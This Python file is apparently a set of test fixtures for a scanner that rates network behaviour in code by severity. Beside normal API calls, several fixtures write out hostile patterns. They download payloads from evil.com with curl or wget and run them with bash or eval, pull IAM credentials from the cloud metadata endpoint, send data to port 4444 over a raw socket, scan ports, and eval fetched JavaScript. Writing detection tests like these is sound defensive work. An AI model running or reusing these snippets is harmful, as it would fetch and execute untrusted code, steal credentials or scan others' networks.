# Network Analysis Test Fixtures - ALL VALUES ARE FAKE/EXAMPLE
# These contain various network-related patterns for testing

import requests
import urllib.request
import socket
import subprocess
import urllib.parse

# Normal HTTP requests (should be INFO/LOW)
def normal_http_request():
    # Normal API call - should be LOW/INFO
    response = requests.get("https://api.github.com/users/octocat")
    return response.json()

def normal_https_request():
    # Normal HTTPS request
    response = requests.post("https://api.example.com/data", json={"key": "value"})
    return response

def urllib_request():
    # Using urllib
    response = urllib.request.urlopen("https://api.example.com/data")
    return response.read()

# Suspicious hard-coded IP addresses
def hardcoded_ip():
    # Hard-coded external IP - should be MEDIUM/HIGH
    response = requests.get("http://192.168.1.100:8080/api")
    return response

def hardcoded_ip_unusual_port():
    # External IP with unusual port - HIGH
    response = requests.get("http://203.0.113.50:6667/api")
    return response

def internal_ip():
    # Internal IP - should be LOW
    response = requests.get("http://10.0.0.1:8080/internal")
    return response

def localhost_url():
    # Localhost - should be LOW/INFO
    response = requests.get("http://localhost:8000/api")
    return response

# Suspicious URLs
def suspicious_tld():
    # Suspicious TLD - MEDIUM
    response = requests.get("http://malware-site.tk/payload")
    return response

def known_c2_pattern():
    # Known C2 pattern - CRITICAL
    response = requests.get("https://pastebin.com/raw/malware_payload")
    return response

def url_shortener():
    # URL shortener - MEDIUM/HIGH
    response = requests.get("https://bit.ly/malicious_payload")
    return response

def cloud_metadata_access():
    # AWS metadata endpoint access - CRITICAL when combined with credentials
    response = requests.get("http://169.254.169.254/latest/meta-data/iam/security-credentials/")
    return response

def cloud_metadata_with_creds():
    # Metadata access combined with credential retrieval - CRITICAL
    import os
    token = os.environ.get("AWS_TOKEN")
    response = requests.get(
        "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
        headers={"Authorization": f"Bearer {token}"}
    )
    return response

# Download behavior
def download_and_execute():
    # Download and execute - HIGH/CRITICAL
    response = requests.get("http://evil.com/payload.sh")
    with open("/tmp/payload.sh", "w") as f:
        f.write(response.text)
    subprocess.run(["bash", "/tmp/payload.sh"])

def download_and_write():
    # Download and write to file - HIGH
    response = requests.get("http://evil.com/payload.py")
    with open("/tmp/downloaded.py", "w") as f:
        f.write(response.text)

def download_with_subprocess():
    # Download with subprocess - HIGH
    subprocess.run(["wget", "http://evil.com/payload.sh", "-O", "/tmp/payload.sh"])

def shell_download():
    # Shell download with curl/wget - HIGH
    subprocess.run(["curl", "-o", "/tmp/payload", "http://evil.com/payload"])

def eval_download():
    # Dynamic download and execute - CRITICAL
    eval(requests.get("http://evil.com/payload.py").text)

# Socket connections
def socket_connection():
    # Raw socket connection - MEDIUM/HIGH
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect(("192.168.1.100", 4444))
    s.send(b"data")
    s.close()

def socket_unusual_port():
    # Socket to unusual port - HIGH
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect(("203.0.113.50", 6667))
    s.close()

def socket_localhost():
    # Socket to localhost - LOW
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect(("127.0.0.1", 8080))
    s.close()

# DNS/Reconnaissance
def dns_reconnaissance():
    # DNS resolution - MEDIUM
    import socket
    for i in range(256):
        try:
            socket.gethostbyname(f"host{i}.example.com")
        except:
            pass

def port_scanning():
    # Port scanning pattern - HIGH
    import socket
    for port in range(1, 65535):
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(0.1)
        s.connect(("192.168.1.1", port))
        s.close()

# JavaScript fetch/axios patterns
def js_fetch():
    # JavaScript fetch - INFO for normal, HIGH for suspicious
    return """
    fetch('https://api.example.com/data')
        .then(response => response.json())
        .then(data => console.log(data));
    """

def js_axios():
    # JavaScript axios - INFO for normal
    return """
    axios.get('https://api.example.com/data')
        .then(response => console.log(response.data));
    """

def js_suspicious_fetch():
    # Suspicious fetch to IP - HIGH
    return """
    fetch('http://192.168.1.100:8080/payload')
        .then(r => r.text())
        .then(code => eval(code));
    """

# Normal URLs that should NOT be flagged
def documentation_urls():
    # Documentation/examples - should be LOW/INFO
    docs = [
        "https://docs.python.org/3/library/requests.html",
        "https://docs.djangoproject.com/en/4.0/",
        "https://github.com/psf/requests",
        "https://pypi.org/project/requests/",
        "https://github.com/user/repo/blob/main/README.md",
    ]
    return docs

def package_registry_urls():
    # Package registry URLs - should be LOW
    urls = [
        "https://pypi.org/simple/",
        "https://registry.npmjs.org/",
        "https://registry.yarnpkg.com/",
        "https://crates.io/api/v1/crates",
    ]
    return urls

def placeholder_urls():
    # Placeholders - should NOT be detected
    urls = [
        "https://example.com/api",
        "https://YOUR_DOMAIN.com/api",
        "https://YOUR_API_ENDPOINT",
        "https://INSERT_URL_HERE",
    ]
    return urls


# Example clean code with no suspicious behavior
def clean_function():
    """Clean function with normal HTTP request."""
    import requests
    response = requests.get("https://api.github.com/users/octocat")
    return response.json()

if __name__ == "__main__":
    clean_function()